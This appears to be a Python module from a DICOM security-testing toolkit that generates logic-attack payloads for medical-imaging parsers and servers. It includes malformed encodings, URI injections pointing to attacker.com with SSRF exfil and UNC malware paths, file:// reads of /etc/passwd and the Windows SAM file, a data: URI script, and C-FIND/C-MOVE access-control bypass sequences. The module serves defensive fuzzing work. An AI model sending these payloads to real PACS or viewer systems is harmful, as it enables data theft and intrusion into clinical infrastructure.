# SPDX-License-Identifier: GPL-2.0-only
from ._common import *

from ._dimse import _cfind_pdata_bytes
from ._injection import _injection_base_dataset
from .cve import CVEAttacks

# =============================================================================
# Logic Attacks - Semantic confusion, state violations
# =============================================================================

class LogicAttacks:
    """
    Attacks targeting DICOM semantic/logic layer.
    """

    @staticmethod
    def transfer_syntax_mismatch() -> AttackResult:
        """File declares one transfer syntax but uses another encoding.

        The mismatch is the attack, so the File Meta group around it is
        conformant — Type 1 elements and a correct (0002,0000) Group Length.
        Without them a reader stops at the header for a reason that has
        nothing to do with the encoding disagreement under test.
        """
        # Declares Explicit VR LE...
        meta = standard_file_meta(transfer_syntax=EXPLICIT_VR_LE_UID)

        # ...but encodes the Data Set as Implicit VR (tag + 4-byte length, no VR)
        data_implicit = struct.pack('<HH', 0x0010, 0x0010)
        data_implicit += struct.pack('<I', 8)
        data_implicit += b'Doe^John'

        file_data = part10_file(meta, dataset=data_implicit)

        return AttackResult(
            name='transfer_syntax_mismatch',
            category='logic',
            payload=file_data,
            description='Meta says Explicit VR, data is Implicit VR',
            expected_behavior='Parser should detect encoding mismatch',
            metadata={
                'coverage_scope': 'file-meta-vs-encoding',
                'bug_class': 'syntax-vs-encoding-mismatch',
                'sop_class_uid': SECONDARY_CAPTURE_SOP_CLASS_UID,
                'sop_instance_uid': DEFAULT_SOP_INSTANCE_UID,
            },
        )

    @staticmethod
    def negotiated_transfer_syntax_mismatch() -> AttackResult:
        """Dataset encoding contradicts the *negotiated* transfer syntax.

        The sibling above is a file-level mismatch: the Part-10 meta header
        declares one syntax and the data uses another, which a receiver can
        catch by reading its own header. This one moves the lie onto the
        association. The presentation context is negotiated as Implicit VR
        Little Endian, so the SCP commits to reading bare ``tag + 4-byte
        length`` elements — but the dataset that arrives is Explicit VR, where
        those same four bytes are a 2-byte VR followed by a 2-byte length.

        There is no meta header on the wire to cross-check against: PS3.5 §7.1
        makes the negotiated context the *only* authority on how to decode the
        C-STORE dataset. A receiver that sniffs the encoding instead of obeying
        the context takes a legacy, rarely exercised path; one that obeys it
        reads ``'OB'`` as a 32-bit length and derives an enormous element
        length from ASCII VR bytes. Either way this is the decode path that
        only ever runs against a peer that is lying.
        """
        ds = _injection_base_dataset()
        ds = ds / Element(0x0028, 0x0010, 'US', 4)               # Rows
        ds = ds / Element(0x0028, 0x0011, 'US', 4)               # Columns
        ds = ds / Element(0x0028, 0x0100, 'US', 8)               # Bits Allocated
        ds = ds / Element(0x7FE0, 0x0010, 'OB', b'\xAA' * 16)    # Pixel Data

        return AttackResult(
            name='negotiated_transfer_syntax_mismatch',
            category='logic',
            # Explicit VR bytes delivered on an Implicit VR context.
            payload=ds.encode(implicit_vr=False),
            description=('Dataset is Explicit VR LE but the presentation '
                         'context negotiates Implicit VR LE'),
            expected_behavior=('SCP should decode per the negotiated context '
                               'and reject the object, not sniff the encoding'),
            metadata={
                'coverage_scope': 'negotiated-syntax-enforcement',
                'bug_class': 'syntax-vs-encoding-mismatch',
                'sop_class_uid': SECONDARY_CAPTURE_SOP_CLASS_UID,
                'sop_instance_uid': DEFAULT_SOP_INSTANCE_UID,
                # Pins what send_cstore negotiates; the payload above is
                # deliberately encoded the other way.
                'transfer_syntax': IMPLICIT_VR_LITTLE_ENDIAN_UID,
                'encoded_transfer_syntax': EXPLICIT_VR_LITTLE_ENDIAN_UID,
                'delivery_hint': 'cstore',
            },
        )

    @staticmethod
    def sop_class_mismatch() -> AttackResult:
        """SOP Class UID doesn't match actual content."""
        ds = Dataset()
        ds = ds / Element(0x0008, 0x0016, 'UI', CT_IMAGE_STORAGE_SOP_CLASS_UID)
        ds = ds / Element(0x0010, 0x0010, 'PN', 'Doe^John')
        # No actual CT-required elements

        return AttackResult(
            name='sop_class_mismatch',
            category='logic',
            payload=ds.encode(),
            description='Claims CT Image but missing CT elements',
            expected_behavior='Validator should reject',
            metadata={
                'coverage_scope': 'sop-class-enforcement',
                'bug_class': 'sop-class-confusion',
                'sop_class_uid': SECONDARY_CAPTURE_SOP_CLASS_UID,
                'sop_instance_uid': DEFAULT_SOP_INSTANCE_UID,
            },
        )

    @staticmethod
    def private_creator_missing() -> AttackResult:
        """Private tag without corresponding private creator."""
        ds = Dataset()
        ds = ds / Element(0x0010, 0x0010, 'PN', 'Doe^John')
        ds = ds / Element.raw(tag=0x00091001, vr='LO', value=b'PrivateData')

        return AttackResult(
            name='private_creator_missing',
            category='logic',
            payload=ds.encode(),
            description='Private tag (0009,1001) without (0009,0010) creator',
            expected_behavior='Parser may misinterpret VR',
            metadata={
                'coverage_scope': 'private-creator-reservation',
                'bug_class': 'unreserved-private-element',
                'sop_class_uid': SECONDARY_CAPTURE_SOP_CLASS_UID,
                'sop_instance_uid': DEFAULT_SOP_INSTANCE_UID,
            },
        )

    @staticmethod
    def uri_ssrf(url: str = 'http://attacker.com/exfil') -> AttackResult:
        """
        URI injection for SSRF. CVE-2024-33606.

        DICOM supports URI-type Value Representations (VR=UR) that some
        viewers may follow without authorization checks.
        """
        ds = Dataset()
        ds = ds / Element(0x0008, 0x1190, 'UR', url)  # Retrieve URI

        return AttackResult(
            name='uri_ssrf',
            category='logic',
            payload=ds.encode(),
            description=f'URI tag pointing to {url}',
            expected_behavior='Viewer should not auto-fetch without auth',
            metadata={'cve': 'CVE-2024-33606', 'url': url}
        )

    @staticmethod
    def file_uri_injection() -> AttackResult:
        """file:// protocol injection. CVE-2024-33606."""
        ds = Dataset()
        ds = ds / Element(0x0008, 0x1190, 'UR', 'file:///etc/passwd')
        ds = ds / Element(0x0040, 0xE010, 'UR', 'file:///C:/Windows/System32/config/SAM')

        return AttackResult(
            name='file_uri_injection',
            category='logic',
            payload=ds.encode(),
            description='file:// URIs in UR tags',
            expected_behavior='Viewer should block file:// protocol',
            metadata={'cve': 'CVE-2024-33606'}
        )

    @staticmethod
    def unc_path_injection() -> AttackResult:
        """UNC path injection. CVE-2024-33606."""
        ds = Dataset()
        ds = ds / Element(0x0008, 0x1190, 'UR', '\\\\attacker.com\\share\\malware.exe')

        return AttackResult(
            name='unc_path_injection',
            category='logic',
            payload=ds.encode(),
            description='UNC path in URI tag',
            expected_behavior='Viewer should block UNC paths',
            metadata={'cve': 'CVE-2024-33606'}
        )

    @staticmethod
    def data_uri_script() -> AttackResult:
        """data: URI with script. CVE-2024-33606."""
        ds = Dataset()
        ds = ds / Element(0x0008, 0x1190, 'UR', 'data:text/html,<script>alert(1)</script>')

        return AttackResult(
            name='data_uri_script',
            category='logic',
            payload=ds.encode(),
            description='data: URI with script in UR tag',
            expected_behavior='Viewer should not execute data: URIs',
            metadata={'cve': 'CVE-2024-33606'}
        )

    @staticmethod
    def cross_service_cfind_on_storage_context() -> AttackResult:
        """Send C-FIND-RQ over a Presentation Context negotiated for Storage.

        Proposes only ``SecondaryCaptureImageStorage`` during A-ASSOCIATE-RQ
        (bypassing query/retrieve-only AE Title enforcement) and then sends a
        ``C-FIND-RQ`` on that storage presentation context to test whether the
        SCP validates abstract syntax per DIMSE command.
        """
        STUDY_ROOT_FIND = '1.2.840.10008.5.1.4.1.2.2.1'
        assoc = raw_associate_rq(
            'TARGET_SCP', 'UNAUTH_SCU', SECONDARY_CAPTURE_SOP_CLASS_UID)
        identifier = (
            Dataset()
            / Element(0x0008, 0x0052, 'CS', 'STUDY')
            / Element(0x0010, 0x0010, 'PN', '*')
            / Element(0x0010, 0x0020, 'LO', '')
            / Element(0x0020, 0x000D, 'UI', '')
        )
        pdata = _cfind_pdata_bytes(identifier, sop_class_uid=STUDY_ROOT_FIND,
                                   message_id=1, implicit_vr=True)
        release = raw_release_rq()
        steps = [assoc, pdata, release]
        return AttackResult(
            name='cross_service_cfind_on_storage_context',
            category='logic',
            payload=b''.join(steps),
            description='Negotiate SecondaryCaptureImageStorage on context ID 1 '
                        '(bypassing qronly AE checks) then send Study Root '
                        'C-FIND-RQ on context ID 1',
            expected_behavior='SCP must verify that the presentation context '
                              'abstract syntax matches C-FIND before executing '
                              'the query',
            metadata={
                'coverage_scope': 'cross-service-presentation-context-auth-bypass',
                'bug_class': 'presentation-context-command-confusion',
                'steps': steps,
            },
        )

    @staticmethod
    def cross_service_cmove_on_verification_context() -> AttackResult:
        """Send C-MOVE-RQ over a Presentation Context negotiated for Verification.

        Companion to ``cross_service_cfind_on_storage_context``: negotiates
        ``VerificationSOPClass`` (``1.2.840.10008.1.1``) to bypass Q/R-only
        AE checks, then sends ``C-MOVE-RQ`` on Context ID 1.
        """
        STUDY_ROOT_MOVE = '1.2.840.10008.5.1.4.1.2.2.2'
        assoc = raw_associate_rq(
            'TARGET_SCP', 'UNAUTH_SCU', VERIFICATION_SOP_CLASS_UID)
        identifier = (
            Dataset()
            / Element(0x0008, 0x0052, 'CS', 'STUDY')
            / Element(0x0020, 0x000D, 'UI', '1.2.3.4.5.1')
        ).encode(implicit_vr=True)
        cmd = CVEAttacks._c_move_rq_command(STUDY_ROOT_MOVE, 'MOVEDEST', 1)
        pdata = CVEAttacks._pdata(1, cmd, identifier)
        release = raw_release_rq()
        steps = [assoc, pdata, release]
        return AttackResult(
            name='cross_service_cmove_on_verification_context',
            category='logic',
            payload=b''.join(steps),
            description='Negotiate Verification (1.2.840.10008.1.1) on context '
                        'ID 1 (bypassing qronly AE checks) then send Study Root '
                        'C-MOVE-RQ on context ID 1',
            expected_behavior='SCP must verify that the presentation context '
                              'abstract syntax permits C-MOVE before exporting',
            metadata={
                'coverage_scope': 'cross-service-presentation-context-auth-bypass',
                'bug_class': 'presentation-context-command-confusion',
                'steps': steps,
            },
        )

    @staticmethod
    def unknown_vr_pixel_and_diffusion_private_tags() -> AttackResult:
        """MR dataset with VR=UN diffusion private tags and VR=UN PixelData.

        Targets DCMTK ``dcmEnableUnknownVRConversion`` handling and MR diffusion
        private-tag readers that cast ``VR=UN`` byte buffers directly to
        numeric types.
        """
        payload = b''.join([
            Element(0x0008, 0x0016, 'UI', MR_IMAGE_STORAGE_SOP_CLASS_UID).encode(),
            Element(0x0008, 0x0018, 'UI', DEFAULT_SOP_INSTANCE_UID).encode(),
            Element(0x0008, 0x0060, 'CS', 'MR').encode(),
            Element(0x0008, 0x0070, 'LO', 'GE MEDICAL SYSTEMS').encode(),
            Element(0x0010, 0x0010, 'PN', 'Diffusion^UNVR').encode(),
            Element(0x0010, 0x0020, 'LO', 'DIFFUN01').encode(),
            Element.raw(0x00190010, b'LO', b'GEMS_ACQU_01').encode(),
            Element.raw(0x0019100C, b'UN', b'1000').encode(),
            Element.raw(0x001910BB, b'UN', b'1.0\\0.0').encode(),
            Element.raw(0x001910BC, b'UN', b'0.0\\1.0').encode(),
            Element.raw(0x001910BD, b'UN', b'0.0\\0.0').encode(),
            Element(0x0020, 0x000D, 'UI', '1.2.3.4.5.1').encode(),
            Element(0x0020, 0x000E, 'UI', '1.2.3.4.5.2').encode(),
            Element(0x0028, 0x0002, 'US', 1).encode(),
            Element(0x0028, 0x0004, 'CS', 'MONOCHROME2').encode(),
            Element(0x0028, 0x0010, 'US', 8).encode(),
            Element(0x0028, 0x0011, 'US', 8).encode(),
            Element(0x0028, 0x0100, 'US', 16).encode(),
            Element(0x0028, 0x0101, 'US', 16).encode(),
            Element(0x0028, 0x0102, 'US', 15).encode(),
            Element(0x0028, 0x0103, 'US', 0).encode(),
            Element.raw(0x00430010, b'LO', b'GEMS_PARM_01').encode(),
            Element.raw(0x00431039, b'UN', b'1000\\0\\0\\0').encode(),
            Element.raw(0x20010010, b'LO', b'Philips Imaging DD 001').encode(),
            Element.raw(0x20011003, b'UN', b'\x00\x00\xfa\x44').encode(),
            Element.raw(0x20050010, b'LO', b'Philips MR Imaging DD 001 ').encode(),
            Element.raw(0x200510B0, b'UN', b'\x00\x00\x80\x3f').encode(),
            Element.raw(0x200510B1, b'UN', b'\x00\x00\x00\x00').encode(),
            Element.raw(0x200510B2, b'UN', b'\x00\x00\x00\x00').encode(),
            Element.raw(0x7FE00010, b'UN', b'\x01\x00' * 64).encode(),
        ])
        return AttackResult(
            name='unknown_vr_pixel_and_diffusion_private_tags',
            category='logic',
            payload=payload,
            description='MR dataset encoding GE/Philips diffusion private tags '
                        'and (7FE0,0010) PixelData with Explicit VR UN',
            expected_behavior='MR diffusion and volume parsers must '
                              'handle VR UN without global flag races or OOB reads',
            metadata={
                'coverage_scope': 'un-vr-diffusion-and-pixel-conversion',
                'bug_class': 'un-vr-reinterpretation',
                'sop_class_uid': MR_IMAGE_STORAGE_SOP_CLASS_UID,
                'sop_instance_uid': DEFAULT_SOP_INSTANCE_UID,
                'transfer_syntax': EXPLICIT_VR_LITTLE_ENDIAN_UID,
                'encoded_transfer_syntax': EXPLICIT_VR_LITTLE_ENDIAN_UID,
            },
        )

    @staticmethod
    def cfind_response_charset_reflection() -> AttackResult:
        """Study Root C-FIND-RQ supplying multi-byte / invalid SpecificCharacterSet.

        Targets SCPs that reflect the client's ``(0008,0005) SpecificCharacterSet``
        into outgoing C-FIND response charset conversion without validating
        supported character sets.
        """
        STUDY_ROOT_FIND = '1.2.840.10008.5.1.4.1.2.2.1'
        identifier = (
            Dataset()
            / Element(0x0008, 0x0005, 'CS', 'ISO 2022 IR 87\\ISO 2022 IR 149\\BOGUS_CS')
            / Element(0x0008, 0x0052, 'CS', 'STUDY')
            / Element(0x0010, 0x0010, 'PN', '*')
            / Element(0x0010, 0x0020, 'LO', '')
            / Element(0x0020, 0x000D, 'UI', '')
        )
        assoc = raw_associate_rq('TARGET_SCP', 'MOVEDEST', STUDY_ROOT_FIND)
        pdata = _cfind_pdata_bytes(identifier, sop_class_uid=STUDY_ROOT_FIND,
                                   message_id=1, implicit_vr=True)
        release = raw_release_rq()
        steps = [assoc, pdata, release]
        return AttackResult(
            name='cfind_response_charset_reflection',
            category='logic',
            payload=b''.join(steps),
            description='Study Root C-FIND-RQ requesting multi-valued / invalid '
                        '(0008,0005) SpecificCharacterSet to probe '
                        'CFindResponseCharset=same response conversion',
            expected_behavior='SCP must validate requested SpecificCharacterSet '
                              'and fall back to UTF-8 cleanly',
            metadata={
                'coverage_scope': 'cfind-response-charset-reflection',
                'bug_class': 'attacker-controlled-output-charset',
                'steps': steps,
            },
        )

    @classmethod
    def all(cls) -> Generator[AttackResult, None, None]:
        """Yield every logic attack payload."""
        yield cls.transfer_syntax_mismatch()
        yield cls.negotiated_transfer_syntax_mismatch()
        yield cls.sop_class_mismatch()
        yield cls.private_creator_missing()
        yield cls.uri_ssrf()
        yield cls.file_uri_injection()
        yield cls.unc_path_injection()
        yield cls.data_uri_script()
        yield cls.cross_service_cfind_on_storage_context()
        yield cls.cross_service_cmove_on_verification_context()
        yield cls.unknown_vr_pixel_and_diffusion_private_tags()
        yield cls.cfind_response_charset_reflection()
